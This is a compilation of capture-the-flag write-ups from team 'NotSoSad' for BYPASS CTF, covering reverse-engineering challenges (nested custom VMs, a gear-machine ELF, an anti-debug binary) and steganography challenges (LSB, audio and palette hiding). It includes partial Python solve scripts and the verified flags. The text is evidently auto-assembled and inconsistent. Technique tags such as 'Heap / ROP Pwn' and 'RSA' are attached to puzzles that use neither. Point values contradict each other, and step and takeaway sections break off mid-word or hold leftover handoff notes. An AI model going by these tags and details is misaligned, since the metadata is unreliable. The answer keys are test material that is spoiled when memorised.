- **Team:** NotSoSad
- **Category:** Reverse Engineering
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Objective
> Inside a deserted Pittsburgh checkpoint, an old FEDRA controller survived long after its operators disappeared. Its memory contains unfamiliar instructions, diagnostic traces and several recorded program states. The controller seems to have been used for something beyond ordinary checkpoint operations. Its final output may still be recoverable if the behavior of the machine can be reconstructed from the surviving records. > > Flag format: BYPASS_CTF{...} Provided Resources: - `Pittsburgh_Checkpoint.cvm` (522,128 bytes; uploaded as `media_1798380722508_f25e2b7b.cvm`)

## Triage & Recon
Analyzed provided Reverse Engineering artifacts.

## Core Approach
#### Challenge Overview `Pittsburgh_Checkpoint.cvm` is a multi-stage container wrapping three nested layers of custom virtual machines and cryptographic/algorithmic puzzles: 1. Layer 1 (`CVM9`): Nine independent 16-bit register VM modules, each with permuted physical registers and opcodes. Recovering each module's register and opcode mappings, executing all 27 embedded programs, and hashing their terminal states derives a key to decrypt an embedded `CVM3` image. 2. Layer 2 (`CVM3`): An 80-byte-cell reversible VM with obfuscated 3-byte instructions (`ASMB`), execution traces with an unknown export permutation and XOR mask (`TRCE`), and a 6,500-instruction program (`PROG`) culminating in `TERM

## Key Steps
1. 1. Pittsburgh Checkpoint: Points: 150 Author: jasuskixd
2. Challenge Description: > Inside a deserted Pittsburgh checkpoint, an old FEDRA controller survived long after its operators disappeared. Its memory contains unfamiliar instructions, diagnostic 
3. Solution: #### Challenge Overview `Pittsburgh_Checkpoint.cvm` is a multi-stage container wrapping three nested layers of custom virtual machines and cryptographic/algorithmic puzzl
4. C. Missing Information: 1. Official Challenge Category: The challenge prompt provided the title (`Pittsburgh Checkpoint`), point value (`150`), and author (`jasuskixd`), but did not specify the 

## Solve Script / Commands
```python
import hashlib
import hmac
import json
import os
import struct
import zlib

MASK = 0xFFFF

OPS = [
    "MOV", "ADD", "SUB", "XOR", "AND", "OR", "ROL", "MUL",
    "LOADI", "LOAD", "STORE", "SWAP", "JNZ", "CMPLT", "ADC", "NOT",
]


def rol16(val, shift):
    s = shift % 16
    return ((val << s) | (val >> (16 - s))) & MASK


def exec_op(op, regs, mem, pc, a, b, c, imm):
    regs = list(regs)
    mem = list(mem)
    next_pc = pc + 1
    if op == "MOV":
        regs[a] = regs[b]
    elif op == "ADD":
        regs[a] = (regs[b] + regs[c]) & MASK
    elif op == "SUB":
        regs[a] = (regs[b] - regs[c]) & MASK
    elif op == "XOR":
        regs[a] = regs[b] ^ regs[c]
    elif op == "AND":
        regs[a] = regs[b] & regs[c]
    elif op == "OR":
        regs[a] = regs[b] | regs[c]
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{7h3_8r0k3n_9473_r3m3m83r5}
```

## Takeaway
1. Official Challenge Category: The challenge prompt provided the title (`Pittsburgh Checkpoint`), point value (`150`), and author (`jasuskixd`), but did not specify the platform's category label (classified above as Reverse Engineering / Custom VM by inference). 2. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was referenced in the request but not attached to this conversation, so formatting followed the explicit structure in the prompt. 5. Truncated Full Answers for Entries 1, 3, 7, 10, and 14: The full serialized canonical answers for a few long records (e.g., Entry 1 Record 0 parse tree, Entry 3 Record 1 16-chunk string, Entry 7 Record 0 tone-pair list and Record 1 32-value

---

### The Machine That Never Ran

- **Team:** NotSoSad
- **Category:** Reverse Engineering
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** RSA, LSB / Stego, ELF / Binary RE, Heap / ROP Pwn

## Objective
> A crate of papers came with a mechanical computer: a 5×6 bed of interchangeable geared parts, driven by a single plunger and a wind-up spring. The machine itself is gone — but someone rebuilt it in software. > > The attached program is the machine. Run it: it shows a tray that was set up and never wound, and asks for the tray after the spring is wound and allowed to run down. Feed it the correct resting tray and it prints the flag. > > Figure out how the machine steps. > > Flag format: BYPASS_CTF{...} Provided Resources: - `the-machine` (ELF 64-bit LSB executable, x86-64, statically linked, stripped, 26,712 bytes)

## Triage & Recon
Analyzed provided Reverse Engineering artifacts.

## Core Approach
#### Challenge Overview The provided binary simulates a 5×6 grid of rotating mechanical gears (`B`, `L`, `F`, `X`, and empty `.` cells). On each turn, a plunger strikes cell `(2, 0)` on its left face (`d = 3`), propagating pulses through connected gear ports and rotating each visited gear. After 7 turns, the user must supply the final 5×6 orientation grid (digits `0`–`3` and `.` for empty cells) to receive the flag. #### Tools Used - `ls`, `file` — file inspection - `readelf` — ELF section headers and entry point lookup - `strings` — quick extraction of embedded text and grid layout strings - `objdump` (Intel syntax) — disassembly of `main` and the recursive step function, and `.rodata` hex 

## Key Steps
1. Challenge Description: > A crate of papers came with a mechanical computer: a 5×6 bed of interchangeable geared parts, driven by a single plunger and a wind-up spring. The machine itself is gon
2. Solution: #### Challenge Overview The provided binary simulates a 5×6 grid of rotating mechanical gears (`B`, `L`, `F`, `X`, and empty `.` cells). On each turn, a plunger strikes c
3. C. Missing Information: 2. Official Challenge Category: Not specified in the original challenge prompt; categorized here as Reverse Engineering based on the task nature. Verify against the BYPAS

## Solve Script / Commands
```python
import subprocess

grid = [
    "XLBBXX",
    "XBLLBX",
    "XLXXF.",
    "FXBBFL",
    "XFFX.B",
]

start_rot = [
    [0,0,0,2,3,1],
    [2,2,3,2,2,2],
    [1,2,0,3,2,0],
    [2,2,3,1,2,3],
    [3,0,3,3,0,0],
]

print("Start check:")
for r in range(5):
    s = "".join("." if grid[r][c] == "." else str(start_rot[r][c]) for c in range(6))
    print(s)

dr = [-1, 0, 1, 0]
dc = [0, 1, 0, -1]

def ports(ch, r):
    if ch == 'B':
        return {(r + 0) & 3, (r + 1) & 3}
    elif ch == 'L':
        return {(r + 0) & 3, (r + 2) & 3}
    elif ch == 'F':
        return {(r + 3) & 3, (r + 0) & 3, (r + 1) & 3}
    elif ch == 'X':
        return {0, 1, 2, 3}
    return set()
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{the_machine_that_never_ran_remembers_who_moved_first}
```

## Takeaway
2. Official Challenge Category: Not specified in the original challenge prompt; categorized here as Reverse Engineering based on the task nature. Verify against the BYPASS CTF 2026 platform.

---

### Tweaked (Reverse Engineering, 200 pts)

- **Team:** NotSoSad
- **Category:** Reverse Engineering
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** ELF / Binary RE

## Objective
Tweaked is a 16,736-byte unstripped ELF64 x86-64 PIE binary (from challenge.c) that conceals its real flag validator behind three classic reverse-engineering layers: (1) an .init_array constructor (boot @ 0x1140) that uses ptrace(PTRACE_TRACEME) and a conditional move (cmove) to corrupt unpacked tables whenever a debugger is attached; (2) an opaque arithmetic predicate in main (0x1240) guarding a decoy verifier (verify_license @ 0x14e0) that produces a fake flag; and (3) a 50-byte per-position substitution-addition-rotation-XOR transform using a custom 256-byte bijective S-box rather than the standard AES S-box.

## Triage & Recon
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): boot Anti-Debug, Opaque Predicate & Algebraic Inversion.
Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.

## Core Approach
3.1 Anti-Debug & Constructor Unpacking (boot @ 0x1140)
Registered in .init_array at 0x3d78, boot (0x1140) executes before main. It invokes ptrace(PTRACE_TRACEME, 0, 0, 0) and uses a branchless cmove instruction to select the unpacking key: 0x3c when untraced (ptrace returns 0), or 0xc3 (= 0x3c ^ 0xff) when traced (ptrace returns -1). Under a debugger, 0xc3 silently corrupts every unpacked table without crashing, misleading naive dynamic analysis. Unpacking with the untraced key (0x3c) recovers five clean .bss structures and sets ready = 1 (0x4040):
SBOX (from eSBOX @ 0x21e0): 256-byte bijective substitution box (custom permutation, distinct from the AES S-box).

## Key Steps
1. Executive Summary: Tweaked is a 16,736-byte unstripped ELF64 x86-64 PIE binary (from challenge.c) that conceals its real flag validator behind three classic reverse-engineering layers: (1) an .init_a
2. Binary & Section Map: An approach-first static triage of the unstripped ELF64 PIE image maps every constructor, validator, .rodata ciphertext table, and .bss runtime state variable before touching dynam
3. Step-by-Step Reversing & Algebraic Inversion: 3.1 Anti-Debug & Constructor Unpacking (boot @ 0x1140)
4. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): boot Anti-Debug, Opaque Predicate & Algebraic Inversion.
5. Lessons Learned & Defensive Takeaways: Pre-main Constructors & Silent Anti-Debug: Always inspect .init_array constructors before trusting runtime memory dumps; branchless anti-debug checks (ptrace + cmove) silently pois

## Verified Flag
```text
BYPASS_CTF{tw34k3d_sb0x_n0t_4es_tr4c3_m3_1f_u_c4n}
```

## Takeaway
Pre-main Constructors & Silent Anti-Debug: Always inspect .init_array constructors before trusting runtime memory dumps; branchless anti-debug checks (ptrace + cmove) silently poison unpacked tables rather than aborting.
Opaque Predicate Recognition: Check parity and algebraic identities on branch conditions—x*(x-1) & 1 is a classic always-even opaque predicate used to steer analysts toward decoy verifiers.
Custom Bijective S-Boxes: Never assume a 256-byte lookup table is standard AES without checking its values; once confirmed bijective, SPN-style byte transforms invert cleanly without brute force.

---

## Steganography

### Breath We Lost

- **Team:** NotSoSad
- **Category:** Steganography
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** RSA, LSB / Stego, Heap / ROP Pwn

## Objective
> The quarantine ward was abandoned before its final patients could be evacuated. Four radiographs remained in the archive, alongside an unfamiliar transmission. > > The last researcher left behind a note: > > "The vocabulary is not on any single plate. Ignore what the eye can see. Even the smallest traces can cancel one another out." > > The surviving transmission reads: > > `bat yak pin ape sun sun rut cup tin fin den elm net dew urn rag elm rut ash net dew rut sap urn rag vet ivy vet elm lid` > > Recover the missing vocabulary and decipher the transmission. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - `The_Breath_We_Lost.zip` (uploaded file `media_1798307069380_6f485163.zip`),

## Triage & Recon
Analyzed provided Steganography artifacts.

## Core Approach
#### Challenge Overview This challenge combines multi-image LSB (least significant bit) steganography with a substitution cipher. Four seemingly ordinary radiograph PNG images hide a shared binary image across their combined LSB planes when combined via bitwise XOR. That hidden image provides a case-sensitive, 3-letter-token-to-character lexicon used to decode the given transmission into the flag. #### Tools Used - `unzip` (CLI archive utility) - `python3` - `Pillow` (`PIL.Image`) - `NumPy` (`numpy`) - Image viewer (`read_file`) to inspect the extracted XOR bit-plane image #### Initial Observations - Extracting `The_Breath_We_Lost.zip` produced four PNG files (`Patient_01.png`–`Patient_04.pn

## Key Steps
1. 1. The Breath we lost: Points: 100 Author: 4N5H-007
2. Challenge Description: > The quarantine ward was abandoned before its final patients could be evacuated. Four radiographs remained in the archive, alongside an unfamiliar transmission. > > The 
3. Solution: #### Challenge Overview This challenge combines multi-image LSB (least significant bit) steganography with a substitution cipher. Four seemingly ordinary radiograph PNG i
4. Save XOR bit 0 image to view: Image.fromarray(((xor_all & 1)  255).astype(np.uint8)).save('xor_lsb.png') Image.fromarray((((xor_all[:,:,0] & 1)  255)).astype(np.uint8)).save('xor_lsb_r.png') Image.fro
5. C. Missing Information: 1. Official challenge category: The prompt did not explicitly list the category name for The Breath we lost (documented above under `Forensics / Steganography` based on c

## Solve Script / Commands
```python
python3 -c "
   from PIL import Image
   import numpy as np

   arrs = [np.array(Image.open(f'extracted/Patient_0{i}.png')) for i in range(1, 5)]
   for i, a in enumerate(arrs, 1):
       rg = np.sum(a[:,:,0] != a[:,:,1])
       rb = np.sum(a[:,:,0] != a[:,:,2])
       gb = np.sum(a[:,:,1] != a[:,:,2])
       print(f'Patient_0{i}: R!=G: {rg}, R!=B: {rb}, G!=B: {gb}')

   xor_all = arrs[0] ^ arrs[1] ^ arrs[2] ^ arrs[3]
   for bit in range(8):
       plane = (xor_all >> bit) & 1
       print(f'XOR bit {bit}: mean={plane.mean():.6f}, unique_per_channel={[np.unique(plane[:,:,c], return_counts=True)[1].tolist() for c in range(3)]}')

   # Save XOR bit 0 image to view
   Image.fromarray(((xor_all & 1) * 255).astype(np.uint8)).save('xor_lsb.png')
   Image.fromarray((((xor_all[:,:,0] & 1) * 255)).astype(np.uint8)).save('xor_lsb_r.png')
   Image.fromarray((((xor_all[:,:,1] & 1) * 255)).astype(np.uint8)).save('xor_lsb_g.png')
   Image.fromarray((((xor_all[:,:,2] & 1) * 255)).astype(np.uint8)).save('xor_lsb_b.png')
   print('Saved xor_lsb images')
   "
```

## Verified Flag
```text
BYPASS_CTF{endure_and_survive}
```

## Takeaway
1. Official challenge category: The prompt did not explicitly list the category name for The Breath we lost (documented above under `Forensics / Steganography` based on challenge content). 2. Reference PDF (`BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf`): Referenced in the recovery request, but not attached to this conversation. Formatting followed the template specified in the prompt instead. 4. File integrity verification (`SHA256SUMS.txt`): Present inside `The_Breath_We_Lost.zip`, but its contents were not read or verified during the solve.

---

### Dead Air Hymn

- **Team:** NotSoSad
- **Category:** Steganography
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Objective
- Author: `jasuskixd` - Category: Steganography / Audio Cryptography - Points: 200 Provided Resources: - `Dead_Air_Hymn.wav` (6,391,070 bytes; PCM signed 16-bit, stereo, 8,000 Hz, 421,349 frames, 52.668625 s; uploaded in this session as `uploaded_media_1798289236337.wav`)

## Triage & Recon
Analyzed provided Steganography artifacts.

## Core Approach
#### Challenge Overview `Dead_Air_Hymn.wav` is a multi-layer steganographic and cryptographic container. It embeds: 1. An initial dispatch seed encoded as differential stereo DTMF packets protected by column-interleaved Hamming(7,4) FEC, framing sync markers (`DABCA1`), and CRC verification (documented via `nrly` chunk; recovered prior to this session as `DISPATCH-E02E116A84FBD5D1175F53FBC32DDDEB1A55AD55EF66B762`). 2. A 55-record encrypted archive stored in the low nibbles of little-endian 16-bit samples inside a custom RIFF chunk (`nARC`), indexed by JSON metadata in the `nIDX` chunk. Each record `1..54` contains two independent computational, mathematical, signal-processing, or combinatori

## Key Steps
1. Challenge Description: - Author: `jasuskixd` - Category: Steganography / Audio Cryptography - Points: 200 Provided Resources: - `Dead_Air_Hymn.wav` (6,391,070 bytes; PCM signed 16-bit, stereo, 
2. Solution: #### Challenge Overview `Dead_Air_Hymn.wav` is a multi-layer steganographic and cryptographic container. It embeds: 1. An initial dispatch seed encoded as differential st
3. C. Missing Information: 1. Original challenge description: The verbatim competition portal prompt for `Dead Air Hymn` was not provided. 2. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.

## Solve Script / Commands
```python
import struct, zlib, hashlib, json, os, numpy as np

WAV_PATH = "/home/gulshan/.gemini/antigravity/brain/c4d5538d-1fac-4e3e-b5b9-ec9cb59da355/.user_uploaded/uploaded_media_1798289236337.wav"
DISPATCH = "DISPATCH-E02E116A84FBD5D1175F53FBC32DDDEB1A55AD55EF66B762"

def extract_records():
    with open(WAV_PATH, "rb") as f:
        f.seek(1686218)
        raw = f.read(4704852)
    arr = np.frombuffer(raw, dtype="<u2")
    nibbles = (arr & 0xF).astype(np.uint8)
    data = ((nibbles[0::2] << 4) | nibbles[1::2]).tobytes()
    recs = []
    off = 0
    while off < len(data) and len(recs) < 55:
        (ln,) = struct.unpack_from("<I", data, off)
        off += 4
        recs.append(data[off:off+ln])
        off += ln
    assert len(recs) == 55
    return recs

def decrypt_record(recs, seq, prev_str):
    ct = recs[seq - 1]
    seed = b"DH" + struct.pack(">I", seq) + prev_str.encode("utf-8")
    ks = hashlib.shake_256(seed).digest(len(ct))
    pt_z = bytes(a ^ b for a, b in zip(ct, ks))
    pt = zlib.decompress(pt_z)
    if pt[:4] == b"NRC4":
        off = 4
        items = []
        while off < len(pt):
            (ln,) = struct.unpack_from("<I", pt, off)
            off += 4
            raw_item = pt[off:off+ln]
            off += ln
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{dead_air_hymn_1d946854842a069aa56e4dec90da72fb}
```

## Takeaway
1. Original challenge description: The verbatim competition portal prompt for `Dead Air Hymn` was not provided. 2. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was referenced in the request but was not attached in the uploaded files directory. 3. Initial audio DTMF recovery scripts/outputs: The differential stereo DTMF decoding, Hamming(7,4) column-interleaved recovery, and 61-byte zlib decompression yielding `DISPATCH-E02E116A84FBD5D1175F53FBC32DDDEB1A55AD55EF66B762` were performed in an earlier session prior to this handoff; no audio-stage script is present in this workspace.

---

### Nocturne Relay

- **Team:** NotSoSad
- **Category:** Steganography
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Objective
> An abandoned radio station breaks years of silence. Its final transmission carries a message from someone long presumed dead. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - Uploaded audio file: `uploaded_media_1798356944553.wav` (local copy at `/home/gulshan-yadav/Downloads/Nocturne_Relay.wav`, `8,549,346` bytes)

## Triage & Recon
Analyzed provided Steganography artifacts.

## Core Approach
#### Challenge Overview `Nocturne_Relay.wav` is a stereo 8000 Hz PCM WAV container embedding two custom metadata chunks (`nrly`, `nIDX`) and a 6.86 MB payload chunk (`nARC`). Solving the challenge requires two stages: 1. Stage 1 (`NR2` DTMF Relay): Decode a clock-stretched, differential-stereo DTMF transmission inside the `data` chunk using a 16-tone pilot, alternating symbol durations, and column-major Hamming(7,4) FEC to recover a `DISPATCH-...` seed token. 2. Stage 2 (`NRC4` Chained Archive): Extract 61 encrypted records from the low nibbles of little-endian `u16` samples in the `nARC` chunk. Each record `seq` is decrypted with `SHAKE256("NR"  prev_utf8)` and zlib-inflated into two JSON s

## Key Steps
1. 1. Nocturne Relay: Points: 250 Solves: 81 Solves Author: `jasuskixd`
2. Challenge Description: > An abandoned radio station breaks years of silence. Its final transmission carries a message from someone long presumed dead. > > Flag format: `BYPASS_CTF{...}` Provide
3. Solution: #### Challenge Overview `Nocturne_Relay.wav` is a stereo 8000 Hz PCM WAV container embedding two custom metadata chunks (`nrly`, `nIDX`) and a 6.86 MB payload chunk (`nAR
4. C. Missing Information: 1. Official Challenge Category: The prompt for Nocturne Relay did not state the competition category (only title, `250` points, `81 Solves`, author `jasuskixd`, and descr

## Solve Script / Commands
```python
import struct, hashlib, zlib, json, pickle, os

SCRATCH = '/home/gulshan-yadav/.gemini/antigravity/brain/7b7411a9-b6aa-45bf-8713-e317e5b20446/scratch'
INIT = 'DISPATCH-8BCA4C20891185CEC89E713653528083E810976A49B54148'

def load_records():
    with open(os.path.join(SCRATCH, 'records.pkl'), 'rb') as f:
        return pickle.load(f)

def decrypt_chunk(seq, prev_str, records=None):
    if records is None:
        records = load_records()
    ct = records[seq - 1]
    seed = b'NR' + struct.pack('>I', seq) + prev_str.encode('utf-8')
    ks = hashlib.shake_256(seed).digest(len(ct))
    raw = bytes(a ^ b for a, b in zip(ct, ks))
    if seq == len(records):
        try:
            pt = zlib.decompress(raw)
            return pt.decode('utf-8')
        except Exception:
            return raw.decode('utf-8')
    pt = zlib.decompress(raw)
    assert pt[:4] == b'NRC4', f'bad magic at seq {seq}: {pt[:8]!r}'
    pos = 4
    items = []
    while pos + 4 <= len(pt):
        ln = struct.unpack('<I', pt[pos:pos+4])[0]
        items.append(json.loads(pt[pos+4:pos+4+ln].decode('utf-8')))
        pos += 4 + ln
    assert pos == len(pt), f'leftover bytes at seq {seq}: {pos} != {len(pt)}'
    return items
```

## Verified Flag
```text
BYPASS_CTF{nocturne_relay_155faf4e66694bf62f8d6094d2c275e6}
```

## Takeaway
1. Official Challenge Category: The prompt for Nocturne Relay did not state the competition category (only title, `250` points, `81 Solves`, author `jasuskixd`, and description). 3. Standalone Per-Chunk Scripts: The 60 chunk solvers were executed inline via `python3 - << 'EOF'` commands during the session rather than saved as individual `.py` files; all decrypted chunk inputs (`chunk_01.json`–`chunk_61.json`) and `records.pkl` remain in the conversation scratch directory. 4. Other Challenges: This conversation covers only Nocturne Relay. Other challenge files/folders in the workspace belong to separate conversations and are not included here.

---

### The Brick Tax (Steganography)

- **Team:** NotSoSad
- **Category:** Steganography
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** Reed-Solomon / ECC, LSB / Stego, SAT / Z3 Solver

## Objective
The Brick Tax hides a multi-layer cryptographic receipt inside a 10×10 mosaic of 24×24-pixel stone tiles. Each tile is rotated/reflected under the dihedral group D4, encoded in a 4-level grayscale palette, and bordered by Hamming(15,11) error-corrected edge dots. An approach-first strategy decomposes the solve into five clean stages:
1. Visual & Layer Triage: Isolate the XOR-recovered tile grid (SOLVED_xor.png) and 6× nearest-neighbor upscaled instruction band (top_text.png).
2. Stone Normalization & Edge Decoding: Canonicalize each 24×24 tile under D4 using corner anchors (BL=0, BR=1, TR=2, TL=3) and decode 400 Hamming(15,11) edge words (d <= 2).

## Triage & Recon
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Tile Normalization, Hamming(15,11), Domino DP & 50-Bit SA.
Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.

## Core Approach
The Brick Tax hides a multi-layer cryptographic receipt inside a 10×10 mosaic of 24×24-pixel stone tiles. Each tile is rotated/reflected under the dihedral group D4, encoded in a 4-level grayscale palette, and bordered by Hamming(15,11) error-corrected edge dots. An approach-first strategy decomposes the solve into five clean stages:
1. Visual & Layer Triage: Isolate the XOR-recovered tile grid (SOLVED_xor.png) and 6× nearest-neighbor upscaled instruction band (top_text.png).
2. Stone Normalization & Edge Decoding: Canonicalize each 24×24 tile under D4 using corner anchors (BL=0, BR=1, TR=2, TL=3) and decode 400 Hamming(15,11) edge words (d <= 2).
3. Core Unpacking: Unpack each 16×16 core with PERM=(0,3,2,1) in 4-row column-major bottom-to-top bands into 64 bytes (SERIAL, 4 facing costs, 54B slice).

## Key Steps
1. Approach-First Methodology & Puzzle Architecture: The Brick Tax hides a multi-layer cryptographic receipt inside a 10×10 mosaic of 24×24-pixel stone tiles. Each tile is rotated/reflected under the dihedral group D4, encoded in a 4
2. Step-by-Step Technical Walkthrough: 3.1 Workspace Triage, Stone Normalization & Hamming(15,11) Edges
3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Tile Normalization, Hamming(15,11), Domino DP & 50-Bit SA.

## Verified Flag
```text
BYPASS_CTF{0n3_p3bbl3_07h3r_w4y_70_v1c70ry}
```

## Takeaway
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Tile Normalization, Hamming(15,11), Domino DP & 50-Bit SA.
Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.

---

### The Colours We Lost (Steganography + OSINT, 150 pts, Author: ANSH-007)

- **Team:** NotSoSad
- **Category:** Steganography
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** LSB / Stego, Heap / ROP Pwn, Geolocation / OSINT, SAT / Z3 Solver

## Objective
The Colours We Lost combines classic RGB least-significant-bit (LSB) spatial steganography with what3words OSINT geocoding. A critical first-principles triage step catches a common operational pitfall: chat-attached JPEG copies undergo lossy re-encoding (4:2:0 chroma subsampling, stripped EXIF/APP markers), which destroys bit-plane 0 payloads. Inspecting the untouched lossless original D:\Downloads\The_Colours_We_Lost.png (1,296,425 bytes, 1920×1080 RGB PNG) in read-only mode reveals three words hidden in bit plane 0 across the R, G, and B channels (///ironic.parties.soggy), which geocode to 18.606929, 73.8751 and round to 3 decimal places for the verified flag BYPASS_CTF{18.607,73.875}.

## Triage & Recon
Inspecting D:\Downloads\The_Colours_We_Lost.png in read-only mode confirms an intact 1,296,425-byte 1920×1080 8-bit RGB PNG with zero trailing bytes after IEND and zero tEXt/zTXt/iTXt metadata chunks—pointing directly to spatial bit-plane steganography.
3. Channel & Bit-Plane Extraction (RGB Order)
Extracting bit plane 0 (val & 1) independently for each color channel across the target region (y = 410..660, x = 110..920) cleanly isolates one uppercase word per channel in standard R -> G -> B order:
4. Geocoding, Coordinate Rounding & Operational Notes

## Core Approach
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Lossless PNG Triage, RGB Bit-Plane 0 Extraction & what3words Geocoding.
Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.

## Key Steps
1. Executive Summary: The Colours We Lost combines classic RGB least-significant-bit (LSB) spatial steganography with what3words OSINT geocoding. A critical first-principles triage step catches a common
2. Triage & Upload-Reencoding Guardrail: Inspecting D:\Downloads\The_Colours_We_Lost.png in read-only mode confirms an intact 1,296,425-byte 1920×1080 8-bit RGB PNG with zero trailing bytes after IEND and zero tEXt/zTXt/i
3. Visual Evidence & Reconstructed Pipeline: Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Lossless PNG Triage, RGB Bit-Plane 0 Extraction & what3words Geocoding.
4. Lessons Learned: Lossless Artifact Discipline: Lossless disk inspection is mandatory for spatial LSB steganography; never analyze chat-compressed or platform-reencoded JPEG derivatives.

## Verified Flag
```text
BYPASS_CTF{18.607,73.875}
```

## Takeaway
Lossless Artifact Discipline: Lossless disk inspection is mandatory for spatial LSB steganography; never analyze chat-compressed or platform-reencoded JPEG derivatives.
Per-Channel Bit-Plane Separation: Always check individual R, G, and B bit planes separately—hiding one word per channel in RGB order is a common multi-channel steganography pattern.
Precision & Formatting: Verify exact coordinate precision requirements (3 decimal places: 18.607, 73.875) before formatting the final flag.

---

### The Drawer Ledger

- **Team:** NotSoSad
- **Category:** Steganography
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** Reed-Solomon / ECC, LSB / Stego, SAT / Z3 Solver

## Objective
The Drawer Ledger conceals a multi-layer cryptographic archive inside an apparently normal 2304×2304 paletted PNG (color_type = 3, bit_depth = 8) with zero trailing bytes after IEND. The covert channel exploits palette aliasing: all 256 PLTE entries collapse to just 64 unique RGB colors, each duplicated 4 times. By partitioning the 256 palette indices into 4 global ink classes of 64 indices, the image renders identical visual pixels while encoding 2 bits per pixel (base-4) across structured sub-regions. Decoding requires reading an 8×8-cell (288×288) instruction grid, inverting row/column permutations anchored by a 16×16 SHA-256 block, unshuffling a 192×192 base-4 rail into inner_raw.bin (DRWR), solving a combinatorial grid-cost SAT instance (minimum_cost = 467324), and decoding three affine-indexed 1024-bit Reed-Muller RM(4,10) views.

## Triage & Recon
Direct inspection of D:\CTF\BypassCTF\drawer\The_Drawer_Ledger (1).png confirms an unmodified PNG container with standard chunk ordering and zero post-IEND data. Palette analysis reveals the exact 64×4 alias structure:

## Core Approach
4.1 Palette Aliasing & 8×8-Cell Grid (288×288) Readout
Because each of the 64 RGB colors appears 4 times in PLTE, every pixel's palette index maps deterministically to one of 4 global ink classes (0..3) of 64 indices each without altering the rendered RGB image. Examining the 2304×2304 canvas as an 8×8-cell grid (288×288 cells) reveals embedded bitmap readout instructions specifying the coordinate geometry and extraction order.
4.2 208×208 Block at (78, 40), SHA-256 Anchor & 192×192 Base-4 Rail Unshuffling

## Key Steps
1. Executive Summary & Threat/Puzzle Model: The Drawer Ledger conceals a multi-layer cryptographic archive inside an apparently normal 2304×2304 paletted PNG (color_type = 3, bit_depth = 8) with zero trailing bytes after IEN
2. Artifact Triage & Container/Filesystem Forensics: Direct inspection of D:\CTF\BypassCTF\drawer\The_Drawer_Ledger (1).png confirms an unmodified PNG container with standard chunk ordering and zero post-IEND data. Palette analysis r
3. Step-by-Step Technical Walkthrough: 4.1 Palette Aliasing & 8×8-Cell Grid (288×288) Readout
4. Visual Evidence & Screenshot Integration: Figure 4.1 — Original Carrier Image (The_Drawer_Ledger (1).png, 2304×2304, 64 unique RGB colors × 4 aliases).
5. Remediation & Defensive Takeaways: Palette Deduplication: Canonicalize indexed PNG palettes by deduplicating identical RGB entries and remapping pixel indices before distribution.

## Verified Flag
```text
BYPASS_CTF{l457_5p00n_54v3d_c1v1l1z4710n}
```

## Takeaway
Palette Deduplication: Canonicalize indexed PNG palettes by deduplicating identical RGB entries and remapping pixel indices before distribution.
Canonical Re-encoding: Re-encode untrusted PNGs into fresh RGB/RGBA buffers to eliminate palette-index side channels.

---

### The Ladder Tax

- **Team:** NotSoSad
- **Category:** Steganography
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Heap / ROP Pwn

## Objective
> Two exhausted survivors documented the least glamorous part of crossing a ruined city. A Firefly survey team kept the same image as a stack of faulty exposures, with a final route somewhere in the recording. > > Flag format: `BYPASS_CTF{...}` > > fyi, these images are ai generated, we ran out of memes xD Provided Resources: - `The_Ladder_Tax.png` — `9,654,177`-byte APNG (`960×960`, RGB, 8-bit, 129 frames), originally located at `/home/gulshan-yadav/Downloads/The_Ladder_Tax.png` and copied to `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/ladder_tax/The_Ladder_Tax.png`. - Note: The copy initially uploaded through the chat interface (`media_1798366135131_287f30ea.jpg`) was re-encoded by the u

## Triage & Recon
Analyzed provided Steganography artifacts.

## Core Approach
#### Challenge Overview `The Ladder Tax` is a multi-stage steganography, tomography, combinatorial optimization, and lattice-cryptanalysis challenge packaged inside a single 129-frame Animated PNG (APNG): 1. Hadamard Exposure Unmixing (Frames 1–8): Recover 8 binary planes hidden across 8 unordered `R = -B` exposure frames, revealing a plain-text specification banner and two SHA-256-verified JSON shards (`LDR0` and `LDR1`). 2. PNG Scanline Filter Log Extraction: Concatenate the PNG scanline filter type bytes (base-5 digits) of Frame 0 and exposures `201..208` to recover 250 exact anchor cells `(y, x, value)`. 3. Finite-Field Radon Tomography (`GF(43)`, Frames 9–128): Decode 120 rung projectio

## Key Steps
1. 1. The Ladder Tax: Points: 150 Author: `jasuskixd`
2. Challenge Description: > Two exhausted survivors documented the least glamorous part of crossing a ruined city. A Firefly survey team kept the same image as a stack of faulty exposures, with a 
